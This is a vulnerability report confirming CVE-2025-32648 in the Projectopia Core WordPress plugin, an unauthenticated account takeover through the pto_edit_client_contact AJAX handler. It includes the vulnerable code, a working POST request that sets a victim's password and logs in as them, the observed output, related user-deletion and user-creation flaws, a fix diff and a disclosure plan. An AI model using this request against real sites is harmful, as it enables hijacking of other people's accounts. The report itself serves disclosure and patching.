# Projectopia Core ≤ 5.1.25.2 — Unauthenticated Account Takeover (client-portal users)

> 🛑 **Already published — CVE-2025-32648** ("Projectopia Unauthenticated Privilege Escalation via
> Account Takeover", CVSS 9.8, CWE-266, Patchstack CNA). NVD: affects *through 5.1.24*; Patchstack
> lists a Privilege Escalation + an IDOR as affecting **≤ 5.1.25.2** (still unpatched in the latest).
> This report is an **independent confirmation of a KNOWN CVE**, not a new discovery — do not file
> as new. If the CVE's advisory names a different function, `pto_edit_client_contact` may be a
> still-unpatched sibling vector worth a vendor heads-up under the same CVE. (CVE check done per
> the "always check existing CVE" rule.)

- **Status:** CONFIRMED (dynamic PoC, local Docker lab) — matches published **CVE-2025-32648**
- **Plugin:** projectopia-core (Projectopia – WP Project Management), version 5.1.25.2
- **Environment:** WordPress 7.0.1, PHP 8.3.32, `wordpress:latest`, local Docker only
- **Class:** Missing Authorization / Broken Access Control → Account Takeover
- **CWE:** CWE-862 (Missing Authorization) + CWE-640 (Improper password recovery / arbitrary password set)
- **CVSS 3.1:** 9.8 vector `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H`
  — *practical scope caveat: the takeover target is limited to `cqpim_client` (client-portal) users, not administrators.* Realistic rating **High–Critical**.
- **Date:** 2026-07-18

---

## Summary

The AJAX handler `pto_edit_client_contact()` is registered on **`wp_ajax_nopriv_`**
(unauthenticated) and its only gate is a WordPress nonce. It then sets an
**attacker-chosen password** on, and issues a **login cookie** for, a user whose ID
is derived entirely from attacker-supplied parameters — with **no capability,
ownership, or `is_user_logged_in()` check**. An unauthenticated attacker can reset
the password of, and log in as, any client-portal account.

The nonce is not an authentication boundary: `PTO_GLOBAL_NONCE` (`'pto-global-nonce'`)
is printed on public front-end shortcode pages (registration / lead / quote forms),
and for logged-out visitors every WordPress nonce is identical — so it is a public
CSRF token any anonymous visitor can read. This is the same "nonce ≠ authz" pattern
confirmed earlier in the mipl-stockist SQLi finding.

## Vulnerable code

`includes/functions/client/client_functions.php`

```php
add_action( "wp_ajax_nopriv_pto_edit_client_contact", "pto_edit_client_contact" );  // :386  (UNAUTHENTICATED)
add_action( "wp_ajax_pto_edit_client_contact", "pto_edit_client_contact" );
function pto_edit_client_contact() {
    check_ajax_referer( PTO_GLOBAL_NONCE, 'pto_nonce' );          // :390  only guard (public token)

    $client_id = isset($_POST['project_id']) ? intval($_POST['project_id']) : '';   // :392  attacker
    $key       = isset($_POST['key'])        ? sanitize_text_field(...$_POST['key']) : '';  // :393 attacker
    $password  = ...$_POST['password'];  $password2 = ...$_POST['password2'];        // :398-399 attacker
    ...
    $contacts = get_post_meta($client_id, 'client_contacts', true);                  // :413
    $user_id  = $contacts[ $key ]['user_id'];                                        // :414  target chosen by attacker
    ...
    if ( ! empty($password) || ! empty($password2) ) {
        if ( $password != $password2 ) { ... }
        else {
            wp_set_password($password2, $user_id);        // :430  arbitrary password set
            if ( empty($admin) ) {
                wp_set_auth_cookie( $user_id, '', '' );    // :432  auto-login as the victim
            }
        }
    }
    ...
}
```

There is **no** `current_user_can(...)`, **no** ownership comparison, and **no**
`is_user_logged_in()` anywhere in the function. Contrast with the sibling handler
`pto_client_update_details()` (:478), which *does* guard the password path with
`if ( $user->ID != $user_id ) { die("Cheatin' uh?"); }` — `pto_edit_client_contact`
is missing exactly that check.

### Why the nonce doesn't help

`projectopia-core.php:36  define('PTO_GLOBAL_NONCE','pto-global-nonce');`
The nonce is emitted for anonymous visitors in public shortcodes, e.g.
`includes/shortcodes/frontend_register.php:87`,
`includes/shortcodes/frontend_lead_form.php:200`,
`includes/shortcodes/frontend_quote.php:213`:
```php
'pto_nonce' : '<?php echo esc_js( wp_create_nonce( PTO_GLOBAL_NONCE ) ); ?>',
```
Logged-out WP nonces are user-0 bound and identical for all anonymous users →
harvestable public CSRF token.

## Attack preconditions

- A page carrying one of the public Projectopia shortcodes (register / lead / quote)
  is reachable — normal for a site using the client portal — to read `pto_nonce`.
- At least one client (`cqpim_client` CPT) with a contact exists (any live portal).
  `project_id` (client post ID) is a sequential integer; `key` is the contact's user
  id — both enumerable, and the nopriv `pto_client_add_contact` handler lets an
  attacker seed a known contact too.

## Reproduction (confirmed)

Local lab seed: victim user `victimclient` (ID 3, role `cqpim_client`, password
`OldPass_123`), client post ID 23, `client_contacts` key `3`. Anonymous nonce
obtained exactly as an attacker would (`wp_create_nonce('pto-global-nonce')` as user 0)
= `c4e824fd84`.

Unauthenticated request (no cookies, no login):
```
POST /wp-admin/admin-ajax.php
Content-Type: application/x-www-form-urlencoded

action=pto_edit_client_contact&pto_nonce=c4e824fd84&project_id=23&key=3
&name=Attacker&phone=555-0000&email=victim@example.com
&password=PwnedByAttacker1&password2=PwnedByAttacker1&admin=&send=0
```

Observed:
```
HTTP 200
{"error":false,"message":"...Update Successful..."}
Set-Cookie: wordpress_logged_in_37d007a56d816107ce5b52c10342db37=...   <- logged in as victim
```
Post-conditions (verified via wp-cli `wp_check_password`):
```
NEWPASS(PwnedByAttacker1)_OK = yes     <- password changed to attacker value
OLDPASS(OldPass_123)_OK      = no      <- old password invalidated (persistent takeover)
```

PoC: `poc/projectopia_takeover_poc.py` (unauthenticated; hard-railed to localhost).

## Related unauthenticated defects (same file, same missing-authorization pattern)

- `pto_remove_client_contact()` (:354, nopriv) — `wp_delete_user($contacts[$key]['user_id'])`
  with only the nonce → unauthenticated deletion of client-contact users.
- `pto_client_add_contact()` (:274, nopriv) — `wp_create_user(...)` + `set_role('cqpim_client')`
  with only the nonce → unauthenticated account/user creation.

(`pto_ajax_reset_conf` password-reset uses an emailed `reset_hash` and is not directly
bypassable without that hash; RNG strength of `pto_random_string` not assessed here.)

## Root cause

Sensitive account-management AJAX actions are exposed to `wp_ajax_nopriv_` and rely on
a nonce as if it were authentication. A nonce only proves the request came from a page
that rendered the token; for logged-out users it authenticates nobody.

## Suggested fix (diff)

```diff
--- a/includes/functions/client/client_functions.php
+++ b/includes/functions/client/client_functions.php
@@ function pto_edit_client_contact() {
     check_ajax_referer( PTO_GLOBAL_NONCE, 'pto_nonce' );
+    // Require an authenticated user who is allowed to manage this client's contacts.
+    if ( ! is_user_logged_in() ) {
+        wp_send_json( array( 'error' => true, 'message' => 'Unauthorized' ) );
+    }
     $client_id = isset($_POST['project_id']) ? intval($_POST['project_id']) : '';
     ...
     $user_id  = $contacts[ $key ]['user_id'];
+    $current  = get_current_user_id();
+    // A client may only edit their own contact record; staff must have the capability.
+    if ( $user_id != $current && ! current_user_can( 'edit_cqpim_clients' ) ) {
+        wp_send_json( array( 'error' => true, 'message' => 'Forbidden' ) );
+    }
```
Apply the same `nopriv` removal + capability/ownership gate to
`pto_remove_client_contact` and `pto_client_add_contact`.

## Disclosure

Record only, per project policy. Notify the vendor (Projectopia / WordPress.org plugin
support) before any public detail; withhold PoC until a patch or ~90-day grace. Good
fit for WPScan (CNA, install-count agnostic) and Patchstack (accepted class: Broken
Access Control, Pre-requisite: Unauthenticated).
